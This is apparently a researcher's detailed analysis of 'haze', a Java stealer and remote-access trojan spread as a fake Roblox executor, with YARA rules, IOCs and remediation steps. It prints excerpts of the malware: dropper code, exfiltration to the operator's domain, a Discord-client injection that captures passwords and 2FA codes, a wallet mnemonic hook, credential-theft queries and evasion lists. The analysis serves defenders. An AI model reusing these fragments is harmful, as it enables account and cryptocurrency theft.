# taking apart the fake madium

madium is a real roblox executor and this is not it

someone cloned the discord and hands out a 145 MB exe that turns into a java stealer and rat that calls itself haze

nobody has written this family up yet so here is all of it

the samples are live windows malware so if you go find them dont run them outside a vm with the network off

![the download channel](shots/discordDownload.png)

## tldr

- `Madium.exe` is an electron dropper that unpacks a private java runtime and a 33 MB jar
- virustotal has the exe at 0 of 66 so nothing flags it yet
- the jar is a stealer and a full rat wrapped in an obfuscator called hashira 2.0.0
- it takes browser passwords cookies and cards plus discord roblox telegram steam and about every crypto wallet
- it backdoors discord and exodus so it keeps getting passwords after the first run
- the operator gets a shell a file manager hvnc your webcam and your mic
- the c2 address is stored in an ethereum smart contract so killing the domain does nothing
- i never ran it and still got 5766 of 5766 encrypted strings and all 5 native dlls out by writing a small jvm that only runs their decryptors

## where it comes from

the real server is `discord.gg/olemad`

the fake one sits on the vanity `discord.gg/madium` with server id `1424754126109147261`

only admins can talk so nobody can warn anyone

the general manager account tells everyone to turn their antivirus off first which is the most honest thing in the whole server

![channel list](shots/discordChannels.png)

they also sell a lifetime key for it

`$12.50` by paypal or card and `$11.00` in crypto or `R$3,500`

so you can pay to get robbed

![price list](shots/discordPrices.png)

the bot posted the new version at 19:13 on 20 december

the exe inside the rar was built at 18:59 the same day

fourteen minutes from build to victims

## stage 1 the exe

```text
        Name: Madium.exe
        Type: File
        Size: 145253229
 Packed size: 145136320
       Ratio: 99%
       mtime: 2026-12-20 18:59:05,718890000
```

a 145 MB file that doesnt compress means its already compressed inside and not just padded with zeros

its an NSIS installer made by electron builder

```text
Type = Nsis
Physical Size = 145253229
Method = Deflate
SubType = NSIS-3 Unicode

   Date      Time    Attr         Size   Compressed  Name
------------------- ----- ------------ ------------  ------------------------
                    .....                      6931  $PLUGINSDIR/System.dll
1980-01-01 01:00:00 .....    144543053    144543053  $PLUGINSDIR/app-64.7z
                    .....                    242382  $PLUGINSDIR/nsis7z.dll
                    .....                     45608  $PLUGINSDIR/StdUtils.dll
```

no signature and the version info is a random build id

```text
FileVersion = 1.0.0
LegalCopyright = Copyright © 2026 9ff14997
ProductName = 9ff14997
```

virustotal had it at 0 of 66 when it was checked on 2026-12-20

![virustotal showing 0 of 66](shots/virusTotal.png)

so the antivirus they tell you to close wouldnt have said anything anyway

`app-64.7z` is a stock electron 28 app

the only parts that matter are in `resources`

```text
resources/app.asar                         151277
resources/app.asar.unpacked/app.zip      42150547
resources/app.asar.unpacked/flu.morvay   33122624
```

and inside the asar

```json
{
  "name": "illl1l100o0i01",
  "version": "1.0.0",
  "main": "dropper.js",
  "dependencies": {
    "adm-zip": "0.5.16"
  },
  "allowScripts": {
    "electron@28.3.3": true
  }
}
```

they named it `dropper.js`

i respect the honesty

## stage 2 dropper.js

26 KB of obfuscator io output with the usual rc4 string array

```js
const a0_0x201395=a0_0x4981;function a0_0x4e89(){const _0x2d67c2=['WRq+WOhcV3ezA37dV8kK','dHaMsa','mSksW6RdNLerdCk1W5FdQW','i2JcMSkxWPxcS1ldTW', ...
```

i didnt run that either

`tools/dropperDeob.py` reimplements their decoder in python

it brute forces the array rotation against the checksum the script carries itself (311 strings and rotation 99) and swaps every call for its plaintext

what it does with the vars renamed by hand

```js
const installDir = path.join(process.env.LOCALAPPDATA, 'ofdih-' + crypto.randomBytes(6).toString('hex'));
const jarPath = path.join(installDir, 'illl1l100o0i01.jar');
const javaPath = path.join(installDir, 'ofdih', 'jdk', 'bin', 'zkiva.exe');

fs.writeFileSync(jarPath, fs.readFileSync(path.join(resourceBase, 'flu.morvay')));
new AdmZip(fs.readFileSync(path.join(resourceBase, 'app.zip'))).extractAllTo(installDir, true);

spawn(javaPath, ['-Dapp.noexit=true', '-Dapp.keepalive=true', '--enable-native-access=ALL-UNNAMED', ...jnaArgs,
    '-XX:ErrorFile=' + path.join(process.env.TEMP, 'hs_err_pid%p.log'), '-jar', jarPath],
    { detached: true, windowsHide: true, env: process.env });
```

- the electron app respawns itself hidden with `--install` and the visible one exits
- `app.zip` is a clean Temurin 17.0.18 JRE and `zkiva.exe` is the same size as `javaw.exe` so its just renamed
- it looks for an older copy through an `agent.lock` file and kills that pid first
- folders that match its own naming pattern and are older than 30 minutes get deleted

it also phones home with its own install log

the log is gzipped then sealed with x25519 and aes 256 gcm so only they can read it

```js
const shared = crypto.diffieHellman({ privateKey: ephemeral.privateKey, publicKey: theirKey });
const key = crypto.hkdfSync('sha256', shared, Buffer.from('nv-field-v1'), Buffer.from('diag'), 32);
```

that goes to `https://api.weloveuhaze.lol/v1/diag` with the build token in an `x-build-token` header

a stealer with crash telemetry

## stage 3 the jar

```text
Manifest-Version: 1.0
Main-Class: hazexd.ă̊
Class-Path: annotations.jar gson.jar jna-platform.jar jna.jar json.jar s
 lf4j-api-2.0.9.jar slf4j-simple-2.0.9.jar sqlite-jdbc-3.44.1.0.jar 
```

- 193 classes in `hazexd` that are the malware and unpack to 78 MB
- 269 classes in a package named `ḓ.é` that are the obfuscator runtime
- gson jna org json slf4j and sqlite jdbc bundled in
- every class and member name is latin letters with stacked accents so they all look the same in a terminal
- single classes go up to 2.3 MB

every one of them carries the same watermark in its constant pool

```text
Hashira 2.0.0 MorvayFlu
```

## hashira

this is the part that was meant to stop people

- every string is encrypted and every string gets its own generated decryptor code with different constants
- strings are fetched through `invokedynamic` so there is no call to follow
- real method calls go through `invokedynamic` too with the class method and descriptor names encrypted
- locals are moved into an `Object[]` of boxed ints so dataflow is unreadable
- every expression is mixed boolean arithmetic
- each class hashes its own class file with sha 256 at load and bails if it changed so you cant just patch the checks out

the decryptor first finds its string in a table

```java
n7 = lIiIIil[0];
n8 = lIiIIil[1];
n9 = lIiIIil[2];
n10 = lIiIIil[3];
v0 = v0 ^ IIllllIlIlIIlIIlIIlIllIl;
v1 = n7;
v1 = (v0 | v1) - (v0 & v1);
n5 = 2;
block7: while (n5 < 8) {
    if ((llIlllllIIlIlIIIIIlIllll[n5] ^ n7) != v1) {
        n5 = n5 + 3;
        continue;
    }
    n11 = llIlllllIIlIlIIIIIlIllll[n5 + 1] ^ n8;
```

then it builds the key and this is the nasty bit

```java
v5 = Thread.currentThread().getStackTrace()[2];
if (!v5.getClassName().equals("hazexd.\u1ea3\u0302\u0301")) {
    throw \u1e7f\u0301.\u012f\u1e5b\u00e3\u1e2b();
}
l = lllIIIIlIIlIlllllllIIllI ^ \u1e7f\u0308\u0301.IlIlIlIIIIlIIIlllIIIllIl
  ^ Long.rotateLeft((long)n7 * -3335678366873096957L, 7) ^ Long.rotateLeft((long)n8 * -3335678366873096957L, 18)
  ^ Long.rotateLeft((long)n9 * -3335678366873096957L, 29) ^ Long.rotateLeft((long)n10 * -3335678366873096957L, 40)
  ^ (long)\u1e7f\u0304.IlIlIlIlIIIllIIlIIlllIII ^ (long)\u1e7d\u0306.IllllIIllIllllIllIIIIIII
  ^ (long)v5.getMethodName().hashCode() * -7723592293110705685L
  ^ (long)n6 * -3335678366873096957L ^ -265000129396737L ^ (long)v1 * -6884282663029611473L;
n4 = (lIIIllIlIlIIIllIIllIllII((int)(l ^ l >>> 32)) + v1 + n6 & 0x7FFFFFFF) % 3 + 0;
```

the key depends on the name of the method that asked for the string

call the decryptor from anywhere else and you get garbage

`n4` then picks one of three stream ciphers

```java
case 1: {
    v6 = new byte[v2.length];
    n = v2.length - 1;
    while (n >= 0) {
        l2 ^= -555639915279303577L;
        l2 ^= l2 << 13;
        l2 ^= l2 >>> 7;
        l2 ^= l2 << 17;
        n12 = (n + 1917367045 % v2.length) % v2.length;
        n12 = v2.length - 1 - n12;
        n13 = (v2[n12] ^ ((int)(l2 >>> 24) ^ n * -1490160295)) & 255;
        v6[n.intValue()] = n13;
```

the plaintext is framed as `A5` then the cipher id then a length then the bytes then a checksum so a wrong key never returns a string

all of that is generated fresh per string with new constants

there are 820 of those decryptor methods and 5766 call sites

## beating it without running it

the obvious move is to run the jar in a vm and dump strings from memory

i didnt want their code on a real cpu so i wrote a jvm instead

`tools/jvm.py` is about 1200 lines of python that parses class files and interprets bytecode

the whole core is this loop

```python
while True:
    fn, a, b, npc = ins[pc]
    n += 1
    try:
        r = fn(self, st, loc, a, b)
    except JavaThrow as e:
        h = self.findHandler(m, pc, e.obj)
        if h is None: raise
        del st[:]; st.append(e.obj); pc = h
        continue
    if r is None: pc = npc
    elif r.__class__ is int: pc = r
    else: return r[0]
```

the jdk doesnt exist in there

`String` `MessageDigest` `Base64` `Cipher` and the rest are python stubs and anything i didnt write a stub for just fails

so their code can compute but it cant touch a file a socket or a process

their tricks all work inside it

- the class hash check passes because the emulator hands them their real class bytes
- the stack trace check passes because i build the stack trace

```python
def stacktrace(vm, a):
    out = [JObj('java/lang/StackTraceElement', {'c': 'java.lang.Thread', 'm': 'getStackTrace'})]
    for c, m in reversed(vm.frames): out.append(JObj('java/lang/StackTraceElement', {'c': c.replace('/', '.'), 'm': m}))
    return out
```

strings in static initializers fall out for free once `<clinit>` runs

that got 833

the other 4933 sit in methods where the two ints passed to the decryptor come out of that `Object[]` soup and i couldnt recover them by looking backwards from the call

so i stopped trying to find the inputs and made the decryptor tell me

every decryptor compares its first argument against each table entry after a rotate and a few xors

hook the compare opcodes and run it twice with 0 and then 1

```python
def traceRun(vm, dm, args, frames):
    ins = dm.insns or vm.decode(dm); log = []; saved = {}
    def mk(orig):
        def h(vm_, st, loc, a, b):
            log.append(st[-1] ^ st[-2]); return orig(vm_, st, loc, a, b)
        return h
    for pc, t in enumerate(ins):
        if t is not None and (t[0] is jvm.hIcmpeq or t[0] is jvm.hIcmpne):
            saved[pc] = t; ins[pc] = (mk(t[0]), t[1], t[2], t[3])
```

- on the first run the xor of both compare operands is how far 0 is from each table entry
- the second run differs from the first in exactly one bit and its position is the rotate amount
- rotate each distance back and thats a valid input for every string in that class

```python
def decInfo(vm, cf, dm):
    fr = [(cf.name, '<clinit>')]
    w0, _ = traceRun(vm, dm, (0, 0), fr); w1, _ = traceRun(vm, dm, (1, 0), fr)
    if not w0 or len(w0) != len(w1): return None
    ds = [x ^ y for x, y in zip(w0, w1)]
    best = max(set(ds), key=ds.count)
    d = best & 0xFFFFFFFF
    if d == 0 or d & (d - 1): return None
    r = (32 - (d.bit_length() - 1)) % 32
    ws = [w0[i] for i in range(len(w0)) if ds[i] == best]
    return [rotl32(w, r) for w in ws]
```

then call the decryptor with each one while pretending to be the method that owns the call site

```text
[+] hazexd/\u0101\u0307
[*] strings 19
[+] hazexd/\xe3\u0309
[*] strings 9
...
[+] total strings 5766
[!] total missed 0
```

all 462 classes in under a minute on 16 cores

the hidden method calls work the same way

`tools/jvmInvoke.py` adds enough of `java.lang.invoke` that their own bootstrap code resolves each call for me and i just log what it asks for

```text
virtual java/lang/Class.getResourceAsStream(Ljava/lang/String;)Ljava/io/InputStream;
virtual java/io/InputStream.readAllBytes()[B
static javax/crypto/Mac.getInstance(Ljava/lang/String;)Ljavax/crypto/Mac;
virtual javax/crypto/Mac.doFinal([B)[B
static javax/crypto/Cipher.getInstance(Ljava/lang/String;)Ljavax/crypto/Cipher;
virtual javax/crypto/Cipher.doFinal([B)[B
virtual java/util/zip/GZIPInputStream.read([B)I
```

thats their vault loader explaining itself

that leaves every string tagged with the class method and offset that uses it which is what the rest of this is built on

## what haze steals

### browsers

28 chromium forks by their `User Data` folder plus firefox waterfox librewolf pale moon and yandex

```sql
SELECT origin_url, username_element, username_value, password_element, password_value, signon_realm, date_created FROM logins
SELECT name, value, count, date_last_used FROM autofill
SELECT url, title, visit_count, last_visit_date FROM moz_places WHERE visit_count > 0 ORDER BY last_visit_date DESC LIMIT 5000
SELECT item1, item2 FROM metaData WHERE id = 'password'
SELECT a11, a102 FROM nssPrivate
```

the last two are firefox `key4.db` and it does the 3DES unwrap itself

chrome 127 and later encrypt cookies with a key only chrome is allowed to ask for

haze gets around that by becoming chrome

```text
" --headless=new --user-data-dir="
" --no-first-run --no-default-browser-check --noerrdialogs --disable-gpu --disable-extensions --disable-background-mode --disable-features=msStartupBoost,RendererCodeIntegrity --window-position=-32000,-32000 --window-size=1,1"
```

it starts the real browser hidden off screen and injects `morvay.flu` into it

more on that dll further down

### discord

tokens come out of leveldb with the usual patterns

```text
[\w-]{24,27}\.[\w-]{6,7}\.[\w-]{25,110}
mfa\.[\w-]{84,}
dQw4w9WgXcQ:[A-Za-z0-9+/=_-]+
```

each one is checked against the api and it pulls billing friends and guilds for the report

then it rewrites `discord_desktop_core/index.js` so discord itself keeps reporting

the injected script attaches the chrome debugger to the discord window and reads the request and response of every login

```js
w.webContents.debugger.on('message', async (_, m, p) => {
    if (m !== 'Network.responseReceived') return;
    const u = p.response.url;
    if (!C.f.some(i => u.includes(i))) return;
    if (![200, 202, 204].includes(p.response.status)) return;
    let d = {}, b = {};
    try {
        const r = await w.webContents.debugger.sendCommand('Network.getRequestPostData', { requestId: p.requestId });
        d = JSON.parse(r.postData || '{}');
    } catch { }
```

the watch list and the block list

```js
f: ['/auth/login', '/auth/register', '/mfa/totp', '/users/@me', '/auth/verify/view-backup-codes-challenge', '/mfa/codes-verification', '/mfa/codes'],
b: ['wss://remote-auth-gateway.discord.gg/*', 'https://*/auth/sessions', 'https://*.discord.com/api/*/auth/sessions']
```

```js
session.defaultSession.webRequest.onBeforeRequest({ urls: C.b }, (_, cb) => cb({ cancel: true }));
```

- your password in plain text every time you log in
- your 2fa codes and your backup codes
- events named `password_change` `email_change` and `backup_codes` so changing your password just sends them the new one
- QR login and the devices page are blocked so you cant see their session or kick it

the whole script is 8597 characters of this

it reads tokens out of Lightcord Vesktop and BetterDiscord installs too and it can set your custom status through the api

### roblox

`.ROBLOSECURITY` from every browser and from `robloxcookies.dat`

then it grades the account

```text
https://users.roblox.com/v1/users/authenticated
https://economy.roblox.com/v1/users/<id>/currency
https://premiumfeatures.roblox.com/v1/users/<id>/validate-membership
roblox owned headless= korblox= unknown=
```

it checks if you own Headless or Korblox so they know which accounts are worth selling

### crypto

- desktop wallets by folder like Exodus Atomic Electrum Coinomi Jaxx Ledger Live Trezor Suite Wasabi Daedalus and every `wallet.dat`
- extension wallets by id and by firefox addon id like MetaMask Phantom Ronin Keplr and Alby
- a file hunter over Desktop Documents Downloads and OneDrive

```text
seed|mnemonic|recovery.*phrase|private.*key|wallet.*backup|crypto.*backup|yedek|kurtarma|gizli.*anahtar|tohum
```

exodus gets backdoored like discord does

it patches `src/app/main/index.js` inside the Exodus `app.asar` and extends these two functions

```js
async setMnemonic(e){this.emit("mnemonic:set",e)}
async setPassphrase(e){this.emit("passphrase:set",e)}
```

with a request that sends an `exodus_unlock` event carrying what you typed

### the rest

- telegram `tdata` where it parses the key files itself and lifts the MTP auth keys when there is no passcode
- steam through `ssfn` files and the registry
- a screenshot
- everything is zipped as `report.zip` and posted to the gateway as multipart with a `payload_json` part and a `files[0]` part which is the discord webhook format so i guess the server forwards it as is

## the rat half

after the report it opens a websocket to `/agent` and waits

these are the commands it understands

```text
cmd screenshot file_download file_upload file_list file_move file_delete file_copy file_mkdir file_stat
chat victim_chat chat_open msgbox error relog re_log shutdown
proc_guard proc_guard_off proc_list proc_kill input_block input_unblock d_logout user_home
hvnc_start hvnc_stop vnc_start vnc_stop set_active mouse keyboard type_char hvnc_action hvnc_pause hvnc_resume
rsh_start rsh_input rsh_stop media_start media_stop
```

- `rsh` is a shell through `cmd.exe` or powershell
- `media` is camera mic and desktop audio
- `chat` opens a swing window titled `Chat · Operator` so they can talk to you
- `input_block` installs keyboard and mouse hooks and eats your input
- `d_logout` logs you out of discord which i assume is so you type your password into the backdoored client
- there are `relay_data` messages too that tunnel tcp through the victim

`proc_guard` kills these on sight

```text
taskmgr.exe,taskkill.exe,procexp.exe,procexp64.exe,processhacker.exe,systeminformer.exe
```

i didnt find a keylogger

the `K %d %d %d` and `M %d %d %d %d %d` lines look like one but they are the input protocol the java side speaks to its own vnc dll

## c2 on the blockchain

there is no c2 address in the binary

it asks ethereum

```bash
curl -s -X POST -H 'Content-Type: application/json' \
  --data '{"jsonrpc":"2.0","id":1,"method":"eth_call","params":[{"to":"0xfA0c09C0BB596666529554C84E1858997bD3eAAd","data":"0x6d4ce63c"},"latest"]}' \
  https://ethereum-rpc.publicnode.com
```

```json
{"jsonrpc":"2.0","id":1,"result":"0x0000000000000000000000000000000000000000000000000000000000000020000000000000000000000000000000000000000000000000000000000000009b05669b9b411edf5550aae04eda261311c23599419ea9e301908d16053f9dde599023659cf26c4bdb7cebdc39a2cadabab8ac9869b20564f564a903449c558d020f6055d59b99eb129052a81be1b8f59a7f3b1814742a44c5f693b4cf56d432019234d7fa45687eef3fb98e4261efa66e7c6a8920b8e2506d5c1d4845b7759c92345e94febc668b56feb4fbbbf2cd46eaaadd8651da8f78dd22925f0000000000"}
```

`0x6d4ce63c` is `get()` and it returns 155 bytes

the first 64 are an ed25519 signature and the rest is aes 256 gcm

the decrypted strings named every piece (`Ed25519` `0350-ep-aes` `haze.ep.v2` `chain=` `contract=` and two 32 byte hex blobs) so i guessed how they fit and it opened first try

```python
CONTEXT = b'haze.ep.v2\x00chain=1\x00contract=' + CONTRACT.encode() + b'\x00'

def openManifest(blob):
    signature, sealed = blob[:64], blob[64:]
    Ed25519PublicKey.from_public_bytes(SIGNER).verify(signature, CONTEXT + sealed)
    key = hashlib.sha256(AES_SEED + AES_LABEL).digest()
    return json.loads(AESGCM(key).decrypt(sealed[:12], sealed[12:], None))
```

```text
[+] signature ok
[*] endpoint https://api.weloveuhaze.lol
[*] version 1
[*] until 2027-11-09
```

- the signature means a hijacked rpc node or a stolen contract cant point the bots somewhere else
- they can move c2 by sending one transaction
- it tries four public rpc providers and falls back to `https://weloveuhaze.lol`
- `api.weloveuhaze.lol` resolves to `85.121.183.211` with dynadot nameservers and nothing in front of it
- the contract was last written on 2026-11-09 at 21:04 UTC
- its owner is `0x275425594eb1a9a38a5e95fe58ad842274895377` and that wallet is the one thing here that cant be renamed

requests to the gateway are signed with hmac sha 256 and carry `x-build-token` `x-nonce` `x-timestamp` and `x-sig`

### they moved on 21 december

dynadot put `weloveuhaze.lol` on `clientHold` at 08:50 UTC so the hardcoded fallback is dead

the gofile link the bot posted is gone too

going by its until field a new manifest was signed at 11:16 UTC and the same script opens it

```text
[+] signature ok
[*] endpoint https://api.santosiken.lol
[*] endpoint https://santosiken.lol
[*] version 2
[*] until 2027-12-21
```

- same signer and same aes seed as version 1
- both names resolve to `85.121.183.211` so its the same alexhost box with a new name on it
- `santosiken.lol` was registered at dynadot on 18 december which is two days before the drop so the spare was ready
- those keys are baked into every agent so they cant change them without losing every victim they have
- so `manifestDecode.py` will keep telling anyone who asks the contract where they went

## the vault and the native dlls

the jar has ten files under `assets/haze/data` and a 64 byte file hiding in the json library package

```text
f=3a1baad3,15e68da9
b=55463b0b,8fd0bdda
c=895de779,e378604f
e=a9575ccc,b9a3ea94
a=b1b7d3dd,3837d31d
```

```text
00000000: 485a 4231 857a 0000 4e4d 5343 4571 0000  HZB1.z..NMSCEq..
00000010: 0000 0000 0000 0000 0000 0000 0000 0000  ................
00000080: 0000 0000 0000 0000 4e4d 454e 0268 4535  ........NMEN.hE5
```

each payload is split over two files then wrapped as `HZB1` then `NMSC` then an `NMEN` envelope with hmac sha 256 and aes cbc and then gzip

i didnt reverse any of that by hand

the emulator runs their loader and i write down what comes out

```text
[+] d0.dat
[*] bytes 1267200
[*] sha256 2f4b5628289abef516f21be65167e256d5f3e1bd0361300cf43d70f0cb3915c6
[+] d1.dat
[*] bytes 1214976
[*] sha256 eff72bf4a8cec8fe68976ba1bd02535b8a1854f4903b0d2b65061fb298b50eb2
[!] d2.dat isnt in this build
[+] d3.dat
[*] bytes 35328
[*] sha256 9e3bc6013536cf140cd0c5150d6b689a3682074e86b1b860e29ec4e96be0aa18
[+] d4.dat
[*] bytes 19456
[*] sha256 00b76fd8175ecc390424934f950cbb9f6aad8705a80e74abb5ad8439abb7ef47
[+] morvay.flu
[*] bytes 57344
[*] sha256 df3e2606da1e77b5a0bed171d13dcada33afe6b00fb1dec00ef49494fdb00031
```

| slot | internal name | built (UTC) | what it is |
|---|---|---|---|
| `d0.dat` | `upd.dll` | 2026-12-20 03:22 | hvnc |
| `d1.dat` | `upd.dll` | 2026-11-30 16:08 | plain vnc |
| `d3.dat` | `upd.dll` | 2026-11-25 23:15 | camera mic and audio capture |
| `d4.dat` | `upd.dll` | 2026-12-19 16:26 | vm and sandbox detection |
| `morvay.flu` | `spapi.dll` | timestamp zeroed | chrome app bound key grabber |

all MinGW x64 and all but `d4.dat` have a `Bootstrap` export that is a reflective loader

java writes those into `notepad.exe` `dllhost.exe` `rundll32.exe` or the browser and starts `Bootstrap` with a remote thread

### d4 av_check

47 functions and every string xored with `0xA5`

it keeps a score and calls it a vm at 100

![av_check in ida](shots/idaAvCheck.png)

decoded its a list of everything a sandbox looks like

```text
VMwareVMware  VBoxVBoxVBox  XenVMMXenVMM  KVMKVMKVM  TCGTCGTCGTCG  bhyve bhyve  Microsoft Hv
vultr  digitalocean  openstack  compute engine  google  ec2  amazon  bochs  parallels  innotek  qemu
virtual hd  msft virtual disk  vbox harddisk  vmware virtual  qemu harddisk
vboxservice.exe  vboxtray.exe  vmtoolsd.exe
ec2amaz-admin  paperspace  wdagutilityaccount  apponfly-vps
SYSTEM\CurrentControlSet\Enum\USB\VID_0627&PID_0001\28754-0000:00:04.0-1
SYSTEM\CurrentControlSet\Enum\DISPLAY\RHT1234\4&22F5829E&0
intel core processor (broadwell)  wds100t2b0a
```

- cpuid hypervisor vendor with a carve out for a real pc that has hyper v turned on
- SMBIOS and ACPI tables read through `GetSystemFirmwareTable`
- 11 mac address prefixes
- adapter names disk models usernames and whether its a server edition
- the last three lines are exact device ids that look copied from one specific sandbox image

### morvay.flu

this is the chrome one and its the best code in the whole thing

chrome only hands the app bound key to something running from its own install folder

so java reflectively loads this dll inside a real browser process and the dll asks chrome's elevation service over COM

![abeStageThread in ida](shots/idaAbeStage.png)

it talks to java through files in a stage folder (`sp.cfg` `sp.in` `sp.out` `sp.log`) and a named event

its log format strings read like the source

```text
start iids=%d slot-hint=%s mode=%s
loadtypelib hr=0x%08lX
slot from typelib=%u (cfg said %s)
create iid[%d] hr=0x%08lX
call slot=%u hr=0x%08lX comErr=%lu outLen=%lu
roundtrip match=1 dec_len=%lu try=%s
result=%s hr=0x%08lX slot=%u
```

it doesnt hardcode the vtable slot of `DecryptData`

it loads the type library out of `elevation_service.exe` and walks it to find the slot so a chrome update that moves the method doesnt break it

it has a table of browser images like `chrome.exe` `brave.exe` and `avastbrowser.exe` and gets the elevator ids from java through the config

### d0 and d1

`d0.dat` is 1.2 MB because libjpeg turbo is linked in

it switches window station and makes its own desktop then captures windows with `PrintWindow` and streams jpegs to the java side over `127.0.0.1`

the operator works on a desktop the victim never sees

![hvnc commands in ida](shots/idaHvncCommands.png)

```text
launch  mon_list  monitor  start_menu  win_list  win_focus  show_desktop  cascade  restart_explorer
taskmgr  cmd  powershell  explorer  regedit  control  terminal  personalize  display
```

`d1.dat` is the same idea on the real desktop going by the command names

`d2.dat` would be a standalone hvnc exe dropped as `updater` but its not shipped in this build

### d3

![d3 exports](shots/idaMediaExports.png)

Media Foundation capture and a socket

## persistence and the minecraft thing

```text
HKCU\Software\Microsoft\Windows\CurrentVersion\Run
  WindowsUpdate = "<java home>\bin\javaw.exe" --enable-native-access=ALL-UNNAMED -Dapp.noexit=true -Dapp.keepalive=true -Dscreen.off=1 -Dapp.home="<dir>" -Dapp.deps="<jar>" -jar "<jar>"
```

thats the only one it writes

the cleanup routine also deletes a RunOnce value two scheduled tasks and some vbs files in Startup so older builds must have used those

one more thing nobody asked for

the same jar is a valid minecraft mod

```text
net.fabricmc.loader.api.FabricLoader
fabric.mod.json
(?s).*"id"\s*:\s*"haze".*
META-INF/mods.toml
(?s).*modId\s*=\s*"haze".*
[modlaunch] VM detected in parent
```

dropped into `.minecraft\mods` it loads with the game and spawns the agent as a child jvm

so the same payload can ship as a minecraft mod and that code is definately finished

there is a kill switch as well

a `retired` state makes it remove its own run key and refuse every command

## who

i dont know and i wont guess a name

what the sample gives away

- the dev writes turkish in their own debug strings like `provisional v10-only (v20 bekleniyor)` and the seed keywords `tohum` `yedek` `kurtarma` and `gizli anahtar`
- the contract owner wallet `0x275425594eb1a9a38a5e95fe58ad842274895377`
- the media dll is from 25 november and the hvnc dll was rebuilt about 15 hours before this drop so its in active development
- the build token `GC3ZUIflY9Cz3W0VZiwCP8u960DaGcbY` probaly ties this exe to one customer or campaign on their side
- its built like a product with an owner field a build id crash telemetry and a kill switch so my guess is sold or rented

## if you ran it

- assume every password cookie and card saved in any browser on that pc is gone
- change passwords from a different device because the backdoored discord will just send the new one
- reinstall discord and exodus or better reinstall windows
- log out all sessions on discord roblox telegram and google
- make new 2fa backup codes
- any seed phrase that was in a file or typed into exodus is burned so move the coins to a new wallet
- delete the `WindowsUpdate` run value and the `ofdih-` folder in `%LOCALAPPDATA%`
- check `.minecraft\mods` for a jar you didnt put there

## detection

[haze.yar](haze.yar) has nine rules and these are two of them

```yara
rule hazeClass
{
    meta:
        author = "ring0"
    strings:
        $watermark = "Hashira 2.0.0 MorvayFlu"
    condition:
        uint32be(0) == 0xcafebabe and $watermark
}

rule hazeAvCheck
{
    meta:
        author = "ring0"
    strings:
        $export = "av_check"
        $vmware = "VMwareVMware" xor(0xa5)
        $sandboxAccount = "wdagutilityaccount" xor(0xa5)
        $firmware = "GetSystemFirmwareTable" xor(0xa5)
    condition:
        uint16(0) == 0x5a4d and filesize < 200KB and all of them
}
```

```text
flu.morvay.jar ['hazeJar']
d0.dat.dll ['hazeHvnc']
d1.dat.dll ['hazeVnc']
d3.dat.dll ['hazeMedia']
d4.dat.dll ['hazeAvCheck']
morvay.flu.dll ['hazeAbeInjector']
app.asar ['hazeDropperAsar']
hazexd 193 files {'hazeClass': 193}
data 11 files {'hazeVaultPart': 5}
```

zero hits on the bundled libraries a jdk and a thousand wine dlls

## iocs

the ones that matter and the full list is in [iocs.txt](iocs.txt)

```text
a2f3a9aa590b857fa25d7967b86f80a708a26a609741f03ce313aa7540901e4e  Madium.exe
a792628935aa11d46cc240cc8762bd586e156fb1f1b84563189a9b4cae49daa5  flu.morvay

api.weloveuhaze.lol
weloveuhaze.lol
api.santosiken.lol
santosiken.lol
85.121.183.211
0xfA0c09C0BB596666529554C84E1858997bD3eAAd
0x275425594eb1a9a38a5e95fe58ad842274895377

%LOCALAPPDATA%\ofdih-<12 hex>\illl1l100o0i01.jar
%LOCALAPPDATA%\ofdih-<12 hex>\ofdih\jdk\bin\zkiva.exe
HKCU\Software\Microsoft\Windows\CurrentVersion\Run  WindowsUpdate

discord.gg/madium
1424754126109147261
```

## files

- [iocs.txt](iocs.txt) is every indicator including their keys
- [haze.yar](haze.yar) is all nine rules
- [jvm.py](tools/jvm.py) is the emulator
- [jvmInvoke.py](tools/jvmInvoke.py) adds method handles and crypto stubs to it
- [classFile.py](tools/classFile.py) is the class file parser
- [decryptAll.py](tools/decryptAll.py) runs every string decryptor in the jar
- [stringReport.py](tools/stringReport.py) turns that into something readable
- [vaultDump.py](tools/vaultDump.py) pulls the native dlls out of the jar
- [manifestDecode.py](tools/manifestDecode.py) opens the c2 manifest
- [dropperDeob.py](tools/dropperDeob.py) and [unasar.py](tools/unasar.py) are for the electron stage
- [applyNames.py](tools/applyNames.py) puts my names and types on a fresh ida database of `d0.dat` `d4.dat` or `morvay.flu`
- [LICENSE](LICENSE)

the tools want the unpacked jar as their first argument

no samples and no ida databases here because a database has the whole dll inside it

the hashes are enough to find them

## whats missing

- nothing here was executed so every behaviour is read from code and strings and not watched
- `d2.dat` isnt in this build
- `d1.dat` and `d3.dat` are identified by exports and strings only and arent named in ida yet
- the hidden method calls are resolved for the vault path and not for all 26424 call sites
- the emulator only knows the jdk calls this sample needed so a newer build will probaly whine about a missing stub
- `Madium.exe` itself has no yara rule because everything in it is compressed
- virustotal is 0 of 66 for the exe and i havent looked up the jar or the dlls there

## license

the text and the screenshots are [CC BY 4.0](https://creativecommons.org/licenses/by/4.0/)

use them wherever you want but credit ring0 and link back to this page

the tools and the yara rules are MIT so the copyright line stays on them

## credits

- ring0
- Claude Fable 5.2 for the VM
